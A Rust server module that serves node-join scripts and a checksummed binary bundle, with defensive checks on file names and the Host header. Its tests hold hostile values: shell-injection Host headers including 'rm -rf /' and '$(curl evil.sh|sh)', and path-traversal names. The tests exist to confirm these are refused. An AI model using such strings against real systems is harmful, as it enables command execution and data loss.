//! One-command node join — the pull-based twin of `ag nodes install`.
//!
//! `ag nodes install` (ADR 0027) pushes from the control plane over ssh, so it
//! needs credentials *to* the host and fails when the control plane cannot
//! reach it. This is the other direction: the host fetches what it needs from
//! the control plane it is joining, so the whole join is one line the operator
//! copies out of the panel and pastes into a shell on the new host:
//!
//! ```text
//! curl -fsSL https://cp.example.com/v1/node/join.sh | sudo bash -s -- --token <t>
//! ```
//!
//! Four endpoints, all deliberately unauthenticated — the enrollment token is
//! what authorizes a join, and it is single-use with a ten-minute TTL, which is
//! what makes a copy-paste command safe to hand out:
//!
//! - `GET /v1/node/join.sh` — the script, with the control plane's own public
//!   URL substituted in so the operator never types it.
//! - `GET /v1/node/install.sh` — the installer the script delegates to. Serving
//!   the same `deploy/install-node.sh` the release tarball ships keeps the join
//!   path and the tarball path on one implementation instead of two that drift.
//! - `GET /v1/node/bundle` — `<name> <size> <sha256>` per file, so the script
//!   can verify what it downloads without a JSON parser on the host.
//! - `GET /v1/node/bundle/{name}` — the bytes, with the same digest in an
//!   `x-agentgrid-sha256` header.
//!
//! The bundle is whatever `AGENTGRID_NODE_DIST` holds — the same directory
//! `ag nodes install` scp's from, so a control plane that can push can also
//! serve. Only the daemon and `adapter-*` files at the top level are exposed:
//! that directory is operator-chosen, and an endpoint that serves "whatever is
//! in this folder" is a file server for anything the control plane can read.

use std::path::{Path, PathBuf};
use std::sync::Arc;

use agentgrid_common::{JoinCommandResponse, JoinVia, NodeStatus};
use axum::body::Body;
use axum::extract::{Path as UrlPath, State};
use axum::http::{header, HeaderMap, StatusCode};
use axum::response::{IntoResponse, Response};
use axum::Json;
use sha2::{Digest, Sha256};

use crate::routes::provision::node_dist_dir;
use crate::AppState;

/// Placeholder in `deploy/join-node.sh`, replaced per request with the URL the
/// node should dial. Kept in the file rather than passed as an argument so the
/// script also works when read from the repo by a human.
const SERVER_PLACEHOLDER: &str = "__AGENTGRID_SERVER__";

const JOIN_SH: &str = include_str!("../../../../../deploy/join-node.sh");
const INSTALL_SH: &str = include_str!("../../../../../deploy/install-node.sh");

/// `GET /v1/node/join.sh`
pub async fn join_script(headers: HeaderMap) -> Response {
    let url = match public_url(&headers) {
        Ok(url) => url,
        Err(msg) => return plain(StatusCode::BAD_REQUEST, &msg),
    };
    let body = JOIN_SH.replace(SERVER_PLACEHOLDER, &url);
    // The token in this script is single-use and short-lived, but it is still a
    // credential and this line is fetched over whatever scheme the operator
    // typed. Say so where they will read it — in the script itself — rather
    // than refusing, because a loopback or LAN install over plain http is a
    // legitimate development setup.
    let body = if url.starts_with("http://") {
        warn_on_plaintext(body)
    } else {
        body
    };
    script_response(body)
}

/// `GET /v1/node/install.sh`
pub async fn install_script() -> Response {
    script_response(INSTALL_SH.to_string())
}

/// Body of `POST /v1/nodes/join-command`.
#[derive(serde::Deserialize)]
pub struct JoinCommandRequest {
    /// The name the daemon will register under. Required: the whole point of
    /// this endpoint over a bare token mint is that the control plane knows
    /// what it is adding, and an unnamed join leaves a record nobody can match
    /// when the host arrives.
    #[serde(default)]
    pub name: String,
    /// `user@host[:port]` as the operator sees the host. Only used to make the
    /// install record readable — nothing dials it.
    #[serde(default)]
    pub host: Option<String>,
    /// Node id or name whose relay should carry the join, for a host that
    /// cannot reach this control plane directly.
    #[serde(default)]
    pub via: Option<String>,
    /// Put `--probe` in the command: the host checks what it can reach before
    /// installing anything and stops if the check fails.
    #[serde(default)]
    pub probe: bool,
}

/// `POST /v1/nodes/join-command`
///
/// Builds the one line an operator pastes on the new host, and records the
/// intent so a host that never arrives stays visible.
///
/// The `--via` case is the reason this is a server endpoint rather than string
/// formatting in the panel: only the control plane knows which nodes announced
/// a relay address, and the address is what the command has to name. Doing it
/// client-side would mean the panel had to list nodes and pick one — the same
/// decision, in a place with less information.
pub async fn join_command(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: axum::body::Bytes,
) -> Response {
    // Parsed by hand for the same reason the token mint does it: a proxy that
    // adds a content-type, or an older client sending nothing, must not turn a
    // helpful endpoint into a 400. An unparseable body is treated as empty,
    // which then fails the `name` check below with a message that says what to
    // send.
    let req = serde_json::from_slice::<JoinCommandRequest>(&body).unwrap_or(JoinCommandRequest {
        name: String::new(),
        host: None,
        via: None,
        probe: false,
    });
    let name = req.name.trim().to_string();
    if name.is_empty() {
        return plain(
            StatusCode::BAD_REQUEST,
            "{\"name\"} is required: it is the name the daemon registers under, and the \
             install record is matched by it when the host arrives",
        );
    }

    // Resolve the relay before minting anything: a token that is spent nowhere
    // is worse than a refused request.
    let via = match req.via.as_deref().map(str::trim).filter(|v| !v.is_empty()) {
        None => None,
        Some(selector) => match resolve_relay(&state, selector).await {
            Ok(v) => Some(v),
            Err((code, msg)) => return plain(code, &msg),
        },
    };

    // Resolve the address before minting anything, for the same reason as the
    // relay above: a token that is spent nowhere is worse than a refused
    // request.
    let server = match &via {
        Some(v) => v.relay_url.clone(),
        None => match public_url(&headers) {
            Ok(url) => url,
            Err(msg) => return plain(StatusCode::BAD_REQUEST, &msg),
        },
    };

    let (token, expires_at) = match state.store.create_enrollment_token().await {
        Ok(v) => v,
        Err(e) => {
            tracing::error!("create_enrollment_token failed: {e}");
            return plain(StatusCode::INTERNAL_SERVER_ERROR, "could not mint a token");
        }
    };
    // The record exists so that "configured but never arrived" is a fact in the
    // database. `host` may be absent, but the name is what enrollment matches
    // on, so the row closes when the host shows up.
    state
        .provisioning
        .record_intent(req.host.as_deref(), Some(&name))
        .await;

    let command = join_line(&server, &token, via.is_some(), req.probe);
    Json(JoinCommandResponse {
        token,
        expires_at,
        command,
        server,
        via,
    })
    .into_response()
}

/// The shell line, and the one place its shape is decided.
///
/// `--server` is passed explicitly **only** when the join goes through a relay.
/// It looks redundant there — the script fetched through the relay already
/// defaults to it — but the default is `AGENTGRID_PUBLIC_URL` when the operator
/// set one, and that address is exactly the one the new host cannot reach. A
/// redundant flag is cheaper than an install that fails at the last step on a
/// machine the operator cannot inspect.
///
/// `--probe` is asked for, never assumed: it costs a round trip and a checksum
/// of the bundle, and an operator who already knows the path works should not
/// pay for it. On a relayed join it is the only thing that distinguishes a
/// relay that forwards from a proxy that merely listens.
fn join_line(server: &str, token: &str, relayed: bool, probe: bool) -> String {
    let base = server.trim_end_matches('/');
    let mut line = format!("curl -fsSL {base}/v1/node/join.sh | sudo bash -s -- --token {token}");
    if relayed {
        line.push_str(&format!(" --server {base}"));
    }
    if probe {
        line.push_str(" --probe");
    }
    line
}

/// Find the node whose relay should carry the join, by id or by name.
///
/// Three refusals are deliberate:
///
/// - **Unknown node → 404.** The selector names something that is not in the
///   fleet; a fallback to a direct join would build a command for a host that
///   cannot use it.
/// - **Revoked node → 409.** A revoked credential cannot reach the control
///   plane, so the relay is gone by definition. Building the command anyway
///   moves the failure onto the host the operator cannot log into.
/// - **Known node, no announced relay → 409.** The node exists but cannot carry
///   traffic (no `AGENTGRID_RELAY_LISTEN`, or a `0.0.0.0` listen with no
///   `AGENTGRID_RELAY_ADVERTISE`). Silently going direct is the failure this
///   whole path exists to remove: the operator asked for a relay *because* the
///   host cannot reach the control plane.
///
/// `offline` is deliberately **not** a refusal: a relay that just went quiet
/// may be back by the time the operator pastes the line, and refusing would
/// make the endpoint guess. The status travels in the response instead, so the
/// CLI and the panel can warn.
///
/// The error is `(status, message)` rather than a `Response`: `Response` is
/// large enough that clippy's `result_large_err` objects to returning it, and
/// the message is what the caller actually needs — `plain` builds the body.
async fn resolve_relay(state: &AppState, selector: &str) -> Result<JoinVia, (StatusCode, String)> {
    // By id, then by name. Not a scan of `list_nodes`: that caps at 1000 rows,
    // so on a larger fleet a valid `--via <name>` came back as "no such node".
    let looked_up = match state.store.get_node(selector).await {
        Ok(Some(n)) => Ok(Some(n)),
        Ok(None) => state.store.get_node_by_name(selector).await,
        Err(e) => Err(e),
    };
    let node = match looked_up {
        Ok(n) => n,
        Err(e) => {
            tracing::error!("relay lookup failed: {e}");
            return Err((
                StatusCode::SERVICE_UNAVAILABLE,
                "could not read the node list".to_string(),
            ));
        }
    };
    let Some(node) = node else {
        return Err((
            StatusCode::NOT_FOUND,
            format!("no node with id or name {selector:?}"),
        ));
    };

    if node.status == NodeStatus::Revoked {
        return Err((
            StatusCode::CONFLICT,
            format!(
                "node {:?} is revoked: a revoked credential cannot reach this control \
                 plane, so it cannot carry another host's join. Re-key it \
                 (`ag nodes rekey`) or name a different relay.",
                node.name
            ),
        ));
    }

    let Some(url) = node.relay_url.clone() else {
        // Two ways to have no dialable address, and they need different fixes.
        // A node that *listens* but announces nothing is a half-configured
        // relay; a node that does not listen is not a relay at all. Saying
        // "set AGENTGRID_RELAY_LISTEN" to the first one sends the operator to a
        // variable they already set.
        let advice = match node.relay_listen.as_deref() {
            Some(listen) => format!(
                "it listens on {listen} but announces no dialable address — set \
                 AGENTGRID_RELAY_ADVERTISE to the address other hosts should dial"
            ),
            None => "set AGENTGRID_RELAY_LISTEN (and AGENTGRID_RELAY_ADVERTISE if it \
                     listens on 0.0.0.0)"
                .to_string(),
        };
        return Err((
            StatusCode::CONFLICT,
            format!("node {:?} is not a relay: {advice}.", node.name),
        ));
    };

    Ok(JoinVia {
        node_id: node.id.clone(),
        name: node.name.clone(),
        relay_url: url,
        status: node.status,
        last_heartbeat_at: node.last_heartbeat_at.clone(),
    })
}

fn script_response(body: String) -> Response {
    (
        StatusCode::OK,
        [
            (header::CONTENT_TYPE, "text/x-shellscript; charset=utf-8"),
            // The body embeds this control plane's URL: a cached copy served
            // after a move would point the next host at the old address.
            (header::CACHE_CONTROL, "no-store"),
        ],
        body,
    )
        .into_response()
}

/// `GET /v1/node/bundle` — `<name> <size> <sha256>` per line.
///
/// The `# arch=` header line is what lets the script refuse to install an
/// x86-64 daemon on an arm host: these binaries were built for the control
/// plane's own platform, not for the joiner's.
pub async fn bundle_manifest(State(_state): State<Arc<AppState>>) -> Response {
    let Some(dir) = node_dist_dir() else {
        return plain(
            StatusCode::NOT_FOUND,
            "no node bundle: set AGENTGRID_NODE_DIST on the control plane to the \
             directory holding agentgrid-node-daemon",
        );
    };
    let mut body = format!(
        "# arch={} os={}\n",
        std::env::consts::ARCH,
        std::env::consts::OS
    );
    for (name, path) in shareable_files(&dir) {
        // A file that cannot be read is skipped rather than failing the whole
        // manifest: one unreadable adapter must not block joining with another.
        let Ok((size, sha)) = digest(&path) else {
            continue;
        };
        body.push_str(&format!("{name} {size} {sha}\n"));
    }
    if !body.lines().any(|l| l.starts_with("agentgrid-node-daemon")) {
        return plain(
            StatusCode::NOT_FOUND,
            "no node bundle: agentgrid-node-daemon is not in AGENTGRID_NODE_DIST",
        );
    }
    (
        StatusCode::OK,
        [
            (header::CONTENT_TYPE, "text/plain; charset=utf-8"),
            (header::CACHE_CONTROL, "no-store"),
        ],
        body,
    )
        .into_response()
}

/// `GET /v1/node/bundle/{name}` — one file from the bundle.
pub async fn bundle_file(
    State(_state): State<Arc<AppState>>,
    UrlPath(name): UrlPath<String>,
) -> Response {
    if !is_shareable(&name) {
        // Not "forbidden": a name outside the allowlist simply does not exist
        // here, and saying so keeps the allowlist out of the response.
        return plain(StatusCode::NOT_FOUND, "no such file in the node bundle");
    }
    let Some(dir) = node_dist_dir() else {
        return plain(StatusCode::NOT_FOUND, "no node bundle configured");
    };
    let path = dir.join(&name);
    // Resolve before reading: a symlink inside the dist dir would otherwise
    // turn this into a reader for any file the control plane can open.
    let Ok(real) = path.canonicalize() else {
        return plain(StatusCode::NOT_FOUND, "no such file in the node bundle");
    };
    let Ok(root) = dir.canonicalize() else {
        return plain(StatusCode::NOT_FOUND, "no node bundle configured");
    };
    if !real.starts_with(&root) || !real.is_file() {
        return plain(StatusCode::NOT_FOUND, "no such file in the node bundle");
    }
    let Ok(bytes) = tokio::fs::read(&real).await else {
        return plain(
            StatusCode::INTERNAL_SERVER_ERROR,
            "could not read the file from the node bundle",
        );
    };
    let sha = hex_digest(&bytes);
    // Built by hand rather than as a tuple: the digest is an owned String and
    // the tuple form needs every header value to be the same type.
    let mut resp = Response::new(Body::from(bytes));
    *resp.status_mut() = StatusCode::OK;
    let headers = resp.headers_mut();
    headers.insert(
        header::CONTENT_TYPE,
        header::HeaderValue::from_static("application/octet-stream"),
    );
    headers.insert(
        header::CACHE_CONTROL,
        header::HeaderValue::from_static("no-store"),
    );
    // Hex cannot carry CR/LF, so this only fails if a future change to
    // `hex_digest` does something surprising — drop the header rather than
    // serve bytes whose digest the script cannot check.
    if let Ok(v) = header::HeaderValue::from_str(&sha) {
        headers.insert(header::HeaderName::from_static("x-agentgrid-sha256"), v);
    }
    resp
}

/// Files in `dir` that the bundle is allowed to expose.
fn shareable_files(dir: &Path) -> Vec<(String, PathBuf)> {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut out: Vec<(String, PathBuf)> = entries
        .flatten()
        .filter_map(|e| {
            let name = e.file_name().to_string_lossy().to_string();
            let path = e.path();
            // `is_file` follows symlinks; the containment check in
            // `bundle_file` is what actually stops an escape, this only keeps
            // directories out of the listing.
            if is_shareable(&name) && path.is_file() {
                Some((name, path))
            } else {
                None
            }
        })
        .collect();
    out.sort_by(|a, b| a.0.cmp(&b.0));
    out
}

/// The allowlist: the daemon and adapters, top level only, plain names.
///
/// `AGENTGRID_NODE_DIST` is a directory an operator points at; serving whatever
/// happens to be in it would make this endpoint a reader for any file the
/// control plane can open (a stray `.env`, a backup, a private key).
fn is_shareable(name: &str) -> bool {
    if name.is_empty() || name.len() > 64 || name.starts_with('.') {
        return false;
    }
    if !name
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
    {
        return false;
    }
    name.starts_with("agentgrid-node-daemon") || name.starts_with("adapter-")
}

fn digest(path: &Path) -> std::io::Result<(u64, String)> {
    use std::io::Read;
    let mut f = std::fs::File::open(path)?;
    let mut hasher = Sha256::new();
    let mut buf = vec![0u8; 64 * 1024];
    let mut size = 0u64;
    loop {
        let n = f.read(&mut buf)?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
        size += n as u64;
    }
    Ok((size, hex(hasher.finalize())))
}

fn hex_digest(bytes: &[u8]) -> String {
    hex(Sha256::digest(bytes))
}

fn hex(d: impl AsRef<[u8]>) -> String {
    d.as_ref().iter().map(|b| format!("{b:02x}")).collect()
}

/// The URL the joining host should dial.
///
/// `AGENTGRID_PUBLIC_URL` wins when set: it is the operator's statement of
/// truth and survives a reverse proxy, a TLS terminator and a `Host` rewrite.
/// Otherwise the request's own `Host` is used, which is what makes the command
/// work with nothing configured.
/// The address this control plane is reachable at, for a script the operator
/// will pipe into `sudo bash`.
///
/// The `Host` header is attacker-influenced — a proxy that forwards a client
/// value, a poisoned cache, DNS rebinding — and the result is substituted into
/// a shell script, so it is **validated, not escaped**. The accepted character
/// set cannot form a quote, a `$`, a backtick or a newline, which makes the
/// substitution safe whatever quoting the script uses.
///
/// An unusable `Host` is refused rather than replaced by a default: a script
/// that silently points at `127.0.0.1` looks fine and fails on a host the
/// operator may not be able to inspect.
fn public_url(headers: &HeaderMap) -> Result<String, String> {
    if let Ok(url) = std::env::var("AGENTGRID_PUBLIC_URL") {
        let url = url.trim().trim_end_matches('/');
        if !url.is_empty() {
            return Ok(url.to_string());
        }
    }
    let host = headers
        .get(header::HOST)
        .and_then(|h| h.to_str().ok())
        .filter(|h| !h.is_empty())
        .unwrap_or("127.0.0.1:7800");
    if !is_plain_host(host) {
        // Not echoed verbatim: the value is hostile by definition here, and a
        // control character in an error body is a way to corrupt a log line or
        // a terminal. Debug-escaped and truncated.
        let shown: String = host.chars().take(64).collect();
        return Err(format!(
            "the Host header {shown:?} is not a plain host[:port]; set \
             AGENTGRID_PUBLIC_URL to the address nodes should dial"
        ));
    }
    let scheme = headers
        .get("x-forwarded-proto")
        .and_then(|h| h.to_str().ok())
        // A proxy chain may send a list ("https, http"); the first entry is the
        // one the client used.
        .map(|p| p.split(',').next().unwrap_or(p).trim())
        .filter(|p| *p == "http" || *p == "https")
        .unwrap_or("http");
    Ok(format!("{scheme}://{host}"))
}

/// The character set a `Host` header may contain for it to be pasted into a
/// shell script: letters, digits, dots, dashes, colons and IPv6 brackets.
fn is_plain_host(host: &str) -> bool {
    !host.is_empty()
        && host.len() <= 255
        && host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '[' | ']' | ':'))
}

/// Insert a warning after the shebang of a script that will be fetched over
/// plain http.
fn warn_on_plaintext(script: String) -> String {
    const WARNING: &str =
        "# WARNING: this control plane answered over plain http. The enrollment\n\
                           # token below travels in clear text and anyone on the path can use it\n\
                           # before it expires. Use https, or pass the token out of band.\n";
    match script.split_once('\n') {
        Some((first, rest)) => format!("{first}\n{WARNING}{rest}"),
        None => format!("{WARNING}{script}"),
    }
}

fn plain(code: StatusCode, msg: &str) -> Response {
    (
        code,
        [(header::CONTENT_TYPE, "text/plain; charset=utf-8")],
        format!("{msg}\n"),
    )
        .into_response()
}

#[cfg(test)]
mod tests {
    use super::*;

    /// `AGENTGRID_PUBLIC_URL` is process-global, so the tests that read or
    /// write it must not run beside each other: saving and restoring is not
    /// enough when another test observes the value in between.
    static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    #[test]
    fn shareable_names_are_the_daemon_and_adapters_only() {
        assert!(is_shareable("agentgrid-node-daemon"));
        assert!(is_shareable("agentgrid-node-daemon.exe"));
        assert!(is_shareable("adapter-mock"));
        assert!(is_shareable("adapter-claude.exe"));
        for bad in [
            "",
            "..",
            ".env",
            "config.json",
            "agentgrid-node-daemon/../../etc/passwd",
            "adapter-mock/../secrets",
            "notes.txt",
            &"a".repeat(65),
        ] {
            assert!(!is_shareable(bad), "{bad:?} must not be shareable");
        }
    }

    #[test]
    fn public_url_prefers_the_configured_value_then_the_host_header() {
        let _guard = ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let saved = std::env::var("AGENTGRID_PUBLIC_URL").ok();
        std::env::set_var("AGENTGRID_PUBLIC_URL", "https://cp.example.com/");
        let mut h = HeaderMap::new();
        h.insert(header::HOST, "ignored:7800".parse().unwrap());
        assert_eq!(public_url(&h).unwrap(), "https://cp.example.com");

        std::env::remove_var("AGENTGRID_PUBLIC_URL");
        let mut h = HeaderMap::new();
        h.insert(header::HOST, "10.0.0.5:7800".parse().unwrap());
        h.insert("x-forwarded-proto", "https, http".parse().unwrap());
        assert_eq!(public_url(&h).unwrap(), "https://10.0.0.5:7800");

        let mut h = HeaderMap::new();
        h.insert(header::HOST, "10.0.0.5:7800".parse().unwrap());
        h.insert("x-forwarded-proto", "javascript".parse().unwrap());
        assert_eq!(
            public_url(&h).unwrap(),
            "http://10.0.0.5:7800",
            "an unknown scheme falls back to http instead of being echoed"
        );

        match saved {
            Some(v) => std::env::set_var("AGENTGRID_PUBLIC_URL", v),
            None => std::env::remove_var("AGENTGRID_PUBLIC_URL"),
        }
    }

    /// The `Host` value ends up inside a script that is piped into `sudo bash`.
    /// Anything that could close a quote or start a substitution must be
    /// refused before the substitution happens, not escaped after it.
    #[test]
    fn a_hostile_host_header_is_refused() {
        let _guard = ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let saved = std::env::var("AGENTGRID_PUBLIC_URL").ok();
        std::env::remove_var("AGENTGRID_PUBLIC_URL");

        for hostile in [
            "evil\"; rm -rf / #",
            "cp.example.com'; id; echo '",
            "$(curl evil.sh|sh)",
            "`id`",
            "a b",
        ] {
            let mut h = HeaderMap::new();
            h.insert(header::HOST, hostile.parse().unwrap());
            let err = public_url(&h).expect_err(&format!("{hostile:?} must be refused"));
            // Echoing the value back is useful ("which header did you send?")
            // as long as it is escaped: a raw newline or ESC would let the
            // header forge a log line or rewrite a terminal.
            assert!(
                !err.chars().any(char::is_control),
                "the refusal must not carry a raw control character: {err:?}"
            );
        }

        // A value the HTTP layer itself refuses never reaches this function;
        // it is listed so the test says so rather than leaving it implied.
        assert!(
            "cp.example.com\nrm -rf /"
                .parse::<axum::http::HeaderValue>()
                .is_err(),
            "a header value with a newline is rejected before any handler runs"
        );

        // No header at all is the loopback default, not a refusal.
        let h = HeaderMap::new();
        assert_eq!(public_url(&h).unwrap(), "http://127.0.0.1:7800");

        // The shapes a real deployment uses must still pass.
        for ok in ["cp.example.com", "10.0.0.5:7800", "[::1]:7800", "localhost"] {
            let mut h = HeaderMap::new();
            h.insert(header::HOST, ok.parse().unwrap());
            assert!(public_url(&h).is_ok(), "{ok:?} must be accepted");
        }

        match saved {
            Some(v) => std::env::set_var("AGENTGRID_PUBLIC_URL", v),
            None => std::env::remove_var("AGENTGRID_PUBLIC_URL"),
        }
    }

    #[test]
    fn a_plaintext_url_puts_a_warning_in_the_script() {
        let script = "#!/usr/bin/env bash\nset -euo pipefail\n".to_string();
        let warned = warn_on_plaintext(script);
        let mut lines = warned.lines();
        assert_eq!(lines.next(), Some("#!/usr/bin/env bash"));
        assert!(
            lines.next().unwrap().starts_with("# WARNING:"),
            "the warning goes directly under the shebang, where a human reading \
             the script will see it"
        );
    }

    #[test]
    fn the_script_carries_the_placeholder_and_the_installer_does_not() {
        assert!(
            JOIN_SH.contains(SERVER_PLACEHOLDER),
            "join.sh must be served with the control plane's URL substituted"
        );
        assert!(
            !INSTALL_SH.contains(SERVER_PLACEHOLDER),
            "install-node.sh takes its server as an argument, not a placeholder"
        );
    }
}
